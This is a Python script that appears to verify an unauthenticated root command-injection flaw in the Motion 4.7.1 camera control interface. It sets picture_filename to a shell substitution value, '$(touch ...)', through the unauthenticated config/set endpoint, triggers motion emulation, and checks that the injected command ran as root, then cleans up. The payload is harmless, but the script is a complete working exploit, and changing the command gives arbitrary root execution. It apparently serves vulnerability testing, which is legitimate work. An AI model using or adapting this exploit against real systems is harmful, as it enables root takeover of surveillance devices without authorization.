#!/usr/bin/env python3
"""Verify the original unauthenticated Motion 4.7.1 control-interface root path."""
from __future__ import annotations

import time
import urllib.error
import urllib.request
from pathlib import Path

BASE = "http://127.0.0.1:7999"
MARKER_DIR = Path("/tmp/cctv-motion-control-2026")
MARKER = MARKER_DIR / "proof"


def set_config(name: str, value: str) -> str:
    # Match Motion 4.7.1's legacy URI parser: only encode the shell metacharacter and spaces.
    encoded_value = value.replace("$", "%24").replace(" ", "%20")
    query = f"{name}={encoded_value}"
    request = urllib.request.Request(
        f"{BASE}/1/config/set?{query}",
        headers={"User-Agent": "Mozilla/5.0"},
        method="GET",
    )
    try:
        with urllib.request.urlopen(request, timeout=8) as response:
            return response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        detail = error.read().decode("utf-8", "replace")
        raise RuntimeError(f"Motion control returned HTTP {error.code}: {detail}") from error


def main() -> None:
    MARKER_DIR.mkdir(mode=0o700, parents=True, exist_ok=True)
    MARKER_DIR.chmod(0o700)
    MARKER.unlink(missing_ok=True)

    cleanup_error = None
    try:
        set_config("picture_output", "on")
        set_config("picture_filename", f"$(touch {MARKER})")
        set_config("emulate_motion", "on")

        deadline = time.monotonic() + 20
        while time.monotonic() < deadline and not MARKER.exists():
            time.sleep(0.25)

        if not MARKER.exists():
            raise RuntimeError("unauthenticated Motion control did not trigger on_picture_save")
        if MARKER.stat().st_uid != 0:
            raise RuntimeError("Motion control command injection did not execute as root")

    finally:
        try:
            set_config("emulate_motion", "off")
            set_config("picture_output", "off")
            set_config("picture_filename", "")
        except Exception as error:
            cleanup_error = error
        MARKER.unlink(missing_ok=True)
        try:
            MARKER_DIR.rmdir()
        except FileNotFoundError:
            pass

    if cleanup_error is not None:
        raise RuntimeError(f"Motion control configuration cleanup failed: {cleanup_error}") from cleanup_error

    print("Unauthenticated Motion 4.7.1 control-interface root path: PASS")


if __name__ == "__main__":
    main()
